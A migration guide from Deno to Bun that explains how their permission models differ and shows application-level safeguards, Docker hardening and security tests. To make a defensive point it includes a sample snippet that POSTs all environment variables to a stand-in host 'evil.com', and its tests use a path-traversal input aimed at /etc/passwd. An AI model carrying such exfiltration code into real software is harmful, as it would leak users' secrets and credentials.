# Deno to Bun: Permission Model Migration

Understanding and adapting to the permission model differences between Deno and Bun.

## Key Difference

**Deno**: Secure by default with explicit permission flags
**Bun**: Full system access by default (like Node.js)

This is a fundamental architectural difference that requires careful consideration during migration.

## Deno Permission Flags

### File System Permissions

```bash
# Deno - explicit permissions required
deno run --allow-read main.ts                    # Read any file
deno run --allow-read=/etc main.ts               # Read specific directory
deno run --allow-write main.ts                   # Write any file
deno run --allow-write=/tmp main.ts              # Write specific directory
```

### Network Permissions

```bash
# Deno - explicit network access
deno run --allow-net main.ts                     # All network access
deno run --allow-net=api.example.com main.ts     # Specific domain
deno run --allow-net=:8000 main.ts               # Specific port
```

### Environment Permissions

```bash
# Deno - explicit env access
deno run --allow-env main.ts                     # All env vars
deno run --allow-env=API_KEY main.ts             # Specific var
```

### Other Permissions

```bash
deno run --allow-run main.ts                     # Run subprocesses
deno run --allow-ffi main.ts                     # Foreign function interface
deno run --allow-hrtime main.ts                  # High-resolution time
deno run --allow-sys main.ts                     # System information
```

### All Permissions

```bash
deno run -A main.ts                              # All permissions (⚠️ use carefully)
```

## Bun: No Permission System

```bash
# Bun - full system access always
bun run main.ts

# No flags needed - all operations allowed
```

## Security Implications

### What Deno Prevents (That Bun Allows)

1. **Unintended File Access**
   - Deno: Must explicitly allow read/write
   - Bun: Can read/write any file

2. **Network Requests**
   - Deno: Must explicitly allow domains
   - Bun: Can connect to any domain

3. **Environment Variables**
   - Deno: Must explicitly allow env access
   - Bun: Can read all env vars

4. **Subprocess Execution**
   - Deno: Must explicitly allow running commands
   - Bun: Can run any command

### Example Security Scenario

**Malicious dependency in Deno:**
```typescript
// This would FAIL without --allow-net
await fetch("https://evil.com/steal-data", {
  method: "POST",
  body: JSON.stringify(Deno.env.toObject())  // Also fails without --allow-env
});
```

**Same code in Bun:**
```typescript
// This WORKS - no permission checks
await fetch("https://evil.com/steal-data", {
  method: "POST",
  body: JSON.stringify(process.env)
});
```

## Migration Strategy

### 1. Audit Permission Requirements

Before migrating, document what permissions your Deno app uses:

```bash
# Find all permission flags in scripts
grep -r "deno run" package.json deno.json .
grep -r "\-\-allow" .

# Common patterns:
# --allow-read=./data
# --allow-write=./logs
# --allow-net=api.example.com
# --allow-env=API_KEY,DATABASE_URL
```

### 2. Code Review for Security

Review code that previously required permissions:

```typescript
// File operations that were restricted in Deno
const data = await Deno.readTextFile("./config.json");

// Network calls that were restricted
await fetch("https://api.example.com/data");

// Environment access that was restricted
const apiKey = Deno.env.get("API_KEY");
```

### 3. Implement Application-Level Security

Since Bun has no permission system, implement security at the application level:

#### Path Validation

```typescript
// Validate file paths before access
import { resolve, normalize } from "path";

function safeReadFile(userPath: string, allowedDir: string) {
  const normalizedPath = normalize(resolve(userPath));
  const allowedPath = normalize(resolve(allowedDir));

  if (!normalizedPath.startsWith(allowedPath)) {
    throw new Error("Access denied: path outside allowed directory");
  }

  return Bun.file(normalizedPath).text();
}

// Usage
await safeReadFile(userInput, "./data");  // Only allows ./data/* access
```

#### Domain Whitelisting

```typescript
// Whitelist allowed domains for fetch
const ALLOWED_DOMAINS = [
  "api.example.com",
  "cdn.example.com"
];

async function safeFetch(url: string, options?: RequestInit) {
  const urlObj = new URL(url);

  if (!ALLOWED_DOMAINS.includes(urlObj.hostname)) {
    throw new Error(`Access denied: ${urlObj.hostname} not in whitelist`);
  }

  return fetch(url, options);
}

// Usage
await safeFetch("https://api.example.com/data");  // ✅ Allowed
await safeFetch("https://evil.com/data");         // ❌ Throws error
```

#### Environment Variable Protection

```typescript
// Limit which env vars can be accessed
const ALLOWED_ENV_VARS = [
  "NODE_ENV",
  "API_KEY",
  "DATABASE_URL"
];

function getEnv(key: string): string | undefined {
  if (!ALLOWED_ENV_VARS.includes(key)) {
    throw new Error(`Access denied: ${key} not in allowed env vars`);
  }

  return process.env[key];
}

// Usage
const apiKey = getEnv("API_KEY");        // ✅ Allowed
const secret = getEnv("AWS_SECRET");     // ❌ Throws error
```

### 4. Containerization for Isolation

Use Docker to provide isolation similar to Deno's permissions:

**Dockerfile with restricted capabilities:**
```dockerfile
FROM oven/bun:1-alpine

# Run as non-root user
RUN addgroup --system --gid 1001 bunuser && \
    adduser --system --uid 1001 bunuser

WORKDIR /app

# Copy only necessary files
COPY --chown=bunuser:bunuser package.json bun.lockb ./
RUN bun install --frozen-lockfile --production

COPY --chown=bunuser:bunuser src ./src

USER bunuser

# Read-only file system (where possible)
# Use Docker volumes for directories that need write access
```

**docker-compose.yml with security:**
```yaml
services:
  app:
    build: .
    security_opt:
      - no-new-privileges:true
    cap_drop:
      - ALL
    cap_add:
      - NET_BIND_SERVICE  # Only if needed
    read_only: true
    tmpfs:
      - /tmp
    volumes:
      - ./data:/app/data:ro      # Read-only data
      - ./logs:/app/logs:rw      # Write-only logs
    environment:
      - NODE_ENV=production
      # Only include necessary env vars
```

### 5. Use Environment-Specific Configurations

```typescript
// config.ts
const isDevelopment = process.env.NODE_ENV === "development";
const isProduction = process.env.NODE_ENV === "production";

export const config = {
  // Restrict file access in production
  dataDir: isProduction ? "/app/data" : "./data",
  allowedHosts: isProduction
    ? ["api.example.com"]
    : ["api.example.com", "localhost"],

  // Enable strict checks in production
  strictMode: isProduction,
};
```

## Security Checklist

When migrating from Deno to Bun:

- [ ] **Audit permissions**: Document all Deno permission flags used
- [ ] **Review file access**: Ensure file operations are restricted to expected paths
- [ ] **Review network calls**: Verify fetch calls only go to trusted domains
- [ ] **Review env usage**: Limit environment variable access
- [ ] **Review subprocess calls**: Validate any command execution
- [ ] **Implement validation**: Add application-level security checks
- [ ] **Use containers**: Deploy in Docker with security constraints
- [ ] **Code review**: Have team review security implications
- [ ] **Dependency audit**: Check npm packages for security issues
- [ ] **Monitor access**: Add logging for sensitive operations

## Testing Security

```typescript
// security.test.ts
import { test, expect } from "bun:test";

test("should reject unauthorized file access", async () => {
  await expect(
    safeReadFile("../../../etc/passwd", "./data")
  ).rejects.toThrow("Access denied");
});

test("should reject unauthorized domains", async () => {
  await expect(
    safeFetch("https://evil.com/api")
  ).rejects.toThrow("not in whitelist");
});

test("should reject unauthorized env vars", () => {
  expect(() => getEnv("AWS_SECRET")).toThrow("not in allowed");
});
```

## Best Practices

1. **Principle of Least Privilege**: Only allow what's necessary
2. **Input Validation**: Validate all user inputs and paths
3. **Dependency Auditing**: Regularly audit npm packages
4. **Container Security**: Use Docker security features
5. **Monitoring**: Log security-sensitive operations
6. **Code Review**: Review permission-related code changes
7. **Environment Separation**: Separate dev/staging/prod environments
8. **Secrets Management**: Use secret managers, not env vars when possible

## Tools and Libraries

- **Path validation**: Built-in `path` module
- **Container security**: Docker, Podman
- **Secrets management**: Vault, AWS Secrets Manager, 1Password
- **Dependency scanning**: `npm audit`, Snyk, Dependabot
- **Runtime monitoring**: Application performance monitoring (APM) tools

## Conclusion

While Bun doesn't have Deno's permission system:

- ✅ You gain npm ecosystem access
- ✅ You get better performance
- ⚠️ You must implement security yourself
- ⚠️ Containerization becomes more important

The trade-off is acceptable for most use cases if you:
1. Understand the implications
2. Implement application-level security
3. Use containers for isolation
4. Audit dependencies regularly
